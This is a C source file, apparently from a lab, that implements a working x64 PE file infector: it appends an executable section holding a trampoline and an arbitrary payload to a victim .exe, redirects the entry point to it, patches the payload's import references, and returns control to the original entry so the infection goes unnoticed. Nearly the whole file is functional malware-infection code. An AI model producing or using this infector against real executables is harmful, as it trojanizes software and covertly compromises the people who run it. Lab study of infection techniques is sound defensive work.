/* cb_infect.c - hidden-payload PE infector for the win-pe-infect lab.
 *
 * Usage: cb_infect.exe <victim.exe> <payload.bin>
 *   Appends a fresh page-aligned "cbpayld" section containing
 *     [trampoline 14B] [payload N bytes]
 *   redirects AddressOfEntryPoint to the trampoline, and patches the
 *   payload's final `jmp rel32` (located by scanning for the unique
 *   E9 00 00 00 00 marker) so that after the payload runs, execution
 *   continues at the ORIGINAL entry RVA. Relative encodings only =>
 *   ASLR-safe (the whole image relocates together).
 *
 * Trampoline (fixed 14 bytes): EB 0C + 13 x NOP -> lands at payload start.
 *
 * Prints INFECT_OK orig_entry=<rva> tramp_rva=<rva> payload=<n> on success.
 */
#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#ifndef IMAGE_THUNK_DATA_ORDINAL_FLAG
#define IMAGE_THUNK_DATA_ORDINAL_FLAG 0x80000000u
#endif

static unsigned char *read_file(const char *path, DWORD *outLen) {
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                          OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return NULL;
    DWORD sz = GetFileSize(h, NULL);
    if (sz == INVALID_FILE_SIZE || sz == 0) { CloseHandle(h); return NULL; }
    unsigned char *buf = (unsigned char *)malloc(sz);
    if (!buf) { CloseHandle(h); return NULL; }
    DWORD got = 0;
    BOOL ok = ReadFile(h, buf, sz, &got, NULL);
    CloseHandle(h);
    if (!ok || got != sz) { free(buf); return NULL; }
    *outLen = sz;
    return buf;
}

/* Map an RVA to a file offset via the section table. mingw's default
   FileAlignment (0x200) makes raw offsets differ from RVAs, so every
   import-table dereference must go through this. RVAs outside all
   sections (our appended blob region) fall back to identity mapping,
   which holds because we append at a page-aligned fileOff == rvaTramp. */
static DWORD rva_to_off(IMAGE_SECTION_HEADER *sect, int nsec, DWORD rva) {
    for (int i = 0; i < nsec; i++) {
        DWORD va = sect[i].VirtualAddress;
        DWORD sz = sect[i].Misc.VirtualSize > sect[i].SizeOfRawData
                       ? sect[i].Misc.VirtualSize : sect[i].SizeOfRawData;
        if (rva >= va && rva < va + sz)
            return sect[i].PointerToRawData + (rva - va);
    }
    return rva;
}

int main(int argc, char **argv) {
    if (argc < 3) { printf("usage: %s <victim.exe> <payload.bin>\n", argv[0]); return 2; }
    const char *victimPath = argv[1];
    const char *payloadPath = argv[2];

    DWORD victimLen = 0, payloadLen = 0;
    unsigned char *pe = read_file(victimPath, &victimLen);
    unsigned char *payload = read_file(payloadPath, &payloadLen);
    if (!pe || !payload) { printf("INFECT_FAIL read\n"); return 1; }

    /* --- parse headers --- */
    if (victimLen < 0x40 || pe[0] != 'M' || pe[1] != 'Z') { printf("INFECT_FAIL mz\n"); return 1; }
    DWORD fh = *(DWORD *)(pe + 0x3C);            /* PE header offset */
    if (fh + 24 > victimLen || memcmp(pe + fh, "PE\0\0", 4) != 0) { printf("INFECT_FAIL pe\n"); return 1; }
    IMAGE_FILE_HEADER *fhdr = (IMAGE_FILE_HEADER *)(pe + fh + 4);
    IMAGE_OPTIONAL_HEADER64 *opt = (IMAGE_OPTIONAL_HEADER64 *)(pe + fh + 24);
    int is64 = (opt->Magic == 0x20B);
    if (!is64) { printf("INFECT_FAIL not64\n"); return 1; }
    WORD nsec = fhdr->NumberOfSections;
    IMAGE_SECTION_HEADER *sect = (IMAGE_SECTION_HEADER *)(pe + fh + 24 + sizeof(IMAGE_OPTIONAL_HEADER64));

    DWORD origEntryRVA = opt->AddressOfEntryPoint;
    DWORD secAlign = opt->SectionAlignment ? opt->SectionAlignment : 0x1000;
    DWORD fileAlign = opt->FileAlignment ? opt->FileAlignment : 0x200;

    /* last section end in RVA space */
    DWORD lastEndRVA = 0;
    for (int i = 0; i < nsec; i++) {
        DWORD end = sect[i].VirtualAddress +
                    (sect[i].Misc.VirtualSize > sect[i].SizeOfRawData
                         ? sect[i].Misc.VirtualSize : sect[i].SizeOfRawData);
        if (end > lastEndRVA) lastEndRVA = end;
    }
    DWORD rvaTramp = ((lastEndRVA + secAlign - 1) / secAlign) * secAlign;
    DWORD trampLen = 14;
    DWORD totalLen = trampLen + payloadLen;
    DWORD newImageBaseRVA = rvaTramp + totalLen;
    /* page-aligned RVA => VA == file offset at the append point */
    DWORD fileOff = rvaTramp;
    if (fileOff >= victimLen) {
        /* extend file with zeros up to the append point */
        unsigned char *tmp = (unsigned char *)realloc(pe, fileOff + totalLen + 64);
        if (!tmp) { printf("INFECT_FAIL alloc\n"); return 1; }
        pe = tmp;
        memset(pe + victimLen, 0, fileOff - victimLen);
        victimLen = fileOff;
    }

    /* --- locate patchable tail jmp in payload: unique E9 00 00 00 00 --- */
    long tailOff = -1;
    for (long i = (long)payloadLen - 5; i >= 0; i--) {
        if (payload[i] == 0xE9 && !memcmp(payload + i + 1, "\x00\x00\x00\x00", 4)) { tailOff = i; break; }
    }
    if (tailOff < 0) { printf("INFECT_FAIL no_tail_jmp\n"); return 1; }
    DWORD tailJmpRVA = rvaTramp + trampLen + (DWORD)tailOff;
    LONG32 disp = (LONG32)(origEntryRVA - (tailJmpRVA + 5));

    /* --- resolve the three kernel32 IAT slot RVAs from the victim's import
       table. The payload references __imp_CreateFileW / __imp_WriteFile /
       __imp_CloseHandle via rip-relative leas whose displacements were
       computed by the linker for the section's ORIGINAL placement inside the
       clean exe. After we append a copy at rvaTramp those targets move, so
       we re-patch the three displacement fields below. --- */
    DWORD iatCreateFileW = 0, iatWriteFile = 0, iatCloseHandle = 0;
    {
        const char *want[3] = { "CreateFileW", "WriteFile", "CloseHandle" };
        DWORD *slot[3] = { &iatCreateFileW, &iatWriteFile, &iatCloseHandle };
        int found[3] = { 0, 0, 0 };
        IMAGE_DATA_DIRECTORY impDir = opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
        if (impDir.VirtualAddress == 0 || impDir.Size == 0) { printf("INFECT_FAIL no_imports\n"); return 1; }
        if (impDir.VirtualAddress >= victimLen || impDir.Size == 0) { printf("INFECT_FAIL impdir_oob\n"); return 1; }
        DWORD impOff = rva_to_off(sect, nsec, impDir.VirtualAddress);
        for (int d = 0; ; d++) {
            IMAGE_IMPORT_DESCRIPTOR *imp = (IMAGE_IMPORT_DESCRIPTOR *)(pe + impOff + d * 20);
            if (imp->Name == 0) break;
            DWORD nameOff = rva_to_off(sect, nsec, imp->Name);
            if (nameOff >= victimLen) { printf("INFECT_FAIL import_name_oob\n"); return 1; }
            const char *libname = (const char *)(pe + nameOff);
            /* OriginalFirstThunk is an RVA into the hint/name table */
            DWORD thunkRVA = imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk;
            if (thunkRVA == 0) continue;
            DWORD thOff = rva_to_off(sect, nsec, thunkRVA);
            IMAGE_THUNK_DATA64 *thBase = (IMAGE_THUNK_DATA64 *)(pe + thOff);
            int idx = 0;
            while (idx < 512 && thBase[idx].u1.AddressOfData != 0) {
                if (thBase[idx].u1.Ordinal & IMAGE_THUNK_DATA_ORDINAL_FLAG) { idx++; continue; }
                DWORD fnOff = rva_to_off(sect, nsec, (DWORD)thBase[idx].u1.AddressOfData);
                if (fnOff + 3 <= victimLen) {
                    const char *fn = (const char *)(pe + fnOff + 2);
                    for (int k = 0; k < 3; k++) {
                        if (!found[k] && strcmp(fn, want[k]) == 0) {
                            /* IAT slot: FirstThunk + 8*index */
                            DWORD iatSlotRVA = imp->FirstThunk + (DWORD)idx * 8;
                            *slot[k] = iatSlotRVA; found[k] = 1;
                        }
                    }
                } else {
                }
                idx++;
            }
        }
        for (int k = 0; k < 3; k++)
            if (!found[k]) { printf("INFECT_FAIL no_iat_%s\n", want[k]); return 1; }
    }

    /* --- re-patch the cross-image lea displacements. The linker computed
       them for the section's ORIGINAL placement inside the clean exe; after
       we append a copy at rvaTramp the IAT targets are reached from a
       different base RIP, so each displacement must be recomputed as
         newDisp = iatSlotRVA - (rvaTramp + trampLen + leaOff + 7)
       Each of the three patterns occurs exactly once in the payload bin.
       Intra-blob references need no patching: both ends shift equally. --- */
    /* 3-byte opcode prefix (REX.W + 8D + ModRM); the disp field follows and is what we patch */
    struct { unsigned char pat[3]; DWORD iatRVA; const char *name; } repatch[3] = {
        { { 0x4C, 0x8D, 0x3D }, iatCreateFileW, "CreateFileW" }, /* lea r15,[rip+disp] */
        { { 0x4C, 0x8D, 0x2D }, iatWriteFile,   "WriteFile"   }, /* lea r13,[rip+disp] */
        { { 0x4C, 0x8D, 0x25 }, iatCloseHandle, "CloseHandle" }, /* lea r12,[rip+disp] */
    };

    /* --- write trampoline + payload at file offset === rvaTramp --- */
    unsigned char *blob = (unsigned char *)malloc(totalLen);
    blob[0] = 0xEB; blob[1] = (unsigned char)(trampLen - 2); /* EB 0C: disp rel to next IP (+2) -> payload start */
    memset(blob + 2, 0x90, trampLen - 2);          /* pad with NOPs */
    memcpy(blob + trampLen, payload, payloadLen);
    *(int32_t *)(blob + trampLen + tailOff + 1) = disp;   /* patch E9 displacement */
    for (int k = 0; k < 3; k++) {
        long hits = 0, hitAt = -1;
        for (long i = 0; i <= (long)payloadLen - 7; i++) {
            if (!memcmp(payload + i, repatch[k].pat, 3)) { hits++; hitAt = i; }
        }
        if (hits != 1) { printf("INFECT_FAIL lea_%s_hits=%ld\n", repatch[k].name, hits); return 1; }
        LONG32 newDisp = (LONG32)((repatch[k].iatRVA + 0) - (rvaTramp + trampLen + (DWORD)hitAt + 7));
        *(int32_t *)(blob + trampLen + hitAt + 3) = newDisp;
    }

    HANDLE h = CreateFileA(victimPath, GENERIC_WRITE | GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("INFECT_FAIL open_w\n"); return 1; }
    SetFilePointer(h, fileOff, NULL, FILE_BEGIN);
    DWORD w = 0;
    BOOL ok = WriteFile(h, blob, totalLen, &w, NULL);
    if (!ok || w != totalLen) { CloseHandle(h); printf("INFECT_FAIL write_blob\n"); return 1; }

    /* --- new section header: append after existing table --- */
    IMAGE_SECTION_HEADER ns;
    memset(&ns, 0, sizeof(ns));
    strcpy((char *)ns.Name, "cbpayld\0");
    ns.Misc.VirtualSize = totalLen;
    ns.VirtualAddress = rvaTramp;
    ns.SizeOfRawData = ((totalLen + fileAlign - 1) / fileAlign) * fileAlign;
    ns.PointerToRawData = fileOff;
    ns.Characteristics = 0xE0000030;               /* WRITE|READ|EXECUTE|CODE (payload stores .written) */
    /* --- extend the file so every later write lands inside it (WriteFile
       cannot grow a regular file past EOF) --- */
    DWORD sectTblOff = fh + 24 + sizeof(IMAGE_OPTIONAL_HEADER64);
    DWORD hdrLen = sizeof(*fhdr) + sizeof(*opt);   /* 20 + 240 */
    DWORD needLen = fileOff + totalLen;
    DWORD hdrEnd = fh + 4 + hdrLen;               /* fhdr starts at fh+4, after "PE\0\0" */
    if (sectTblOff + (DWORD)(nsec + 1) * sizeof(ns) > needLen)
        needLen = sectTblOff + (DWORD)(nsec + 1) * sizeof(ns);
    if (hdrEnd > needLen) needLen = hdrEnd;
    if (needLen > victimLen) {
        SetFilePointer(h, needLen, NULL, FILE_BEGIN);   /* SetEndOfFile uses ptr pos */
        if (!SetEndOfFile(h)) { CloseHandle(h); printf("INFECT_FAIL ext_file\n"); return 1; }
    }

    SetFilePointer(h, sectTblOff + (DWORD)nsec * sizeof(ns), NULL, FILE_BEGIN);
    ok = WriteFile(h, &ns, sizeof(ns), &w, NULL);      /* free slot nsec of the table */
    if (!ok || w != sizeof(ns)) { CloseHandle(h); printf("INFECT_FAIL write_secthdr\n"); return 1; }

    /* --- persist patched headers: NumberOfSections (fh+6) + entry + SizeOfImage.
       File header and optional header are adjacent in memory (opt == fhdr+20),
       so one contiguous write from fh covers all three fields. --- */
    _Static_assert(sizeof(IMAGE_FILE_HEADER) == 20, "fhdr size");
    _Static_assert(offsetof(IMAGE_FILE_HEADER, NumberOfSections) == 2, "nsec off");
    _Static_assert(offsetof(IMAGE_OPTIONAL_HEADER64, AddressOfEntryPoint) == 0x10, "entry off");
    _Static_assert(offsetof(IMAGE_OPTIONAL_HEADER64, SizeOfImage) == 0x38, "soi off");
    fhdr->NumberOfSections = (WORD)(nsec + 1);
    opt->AddressOfEntryPoint = rvaTramp;
    opt->SizeOfImage = newImageBaseRVA + secAlign - 1 >= newImageBaseRVA
                       ? ((newImageBaseRVA + secAlign - 1) / secAlign) * secAlign : newImageBaseRVA;
    SetFilePointer(h, fh + 4, NULL, FILE_BEGIN);        /* start of IMAGE_FILE_HEADER */
    ok = WriteFile(h, fhdr, hdrLen, &w, NULL);          /* 20 + 240 bytes */
    CloseHandle(h);
    if (!ok || w != hdrLen) { printf("INFECT_FAIL write_opt\n"); return 1; }

    printf("INFECT_OK orig_entry=0x%x tramp_rva=0x%x payload=%lu tail_jmp_off=%ld disp=0x%x\n",
           origEntryRVA, rvaTramp, (unsigned long)payloadLen, (long)tailOff, (unsigned)(disp & 0xFFFFFFFF));
    free(pe); free(payload); free(blob);
    return 0;
}
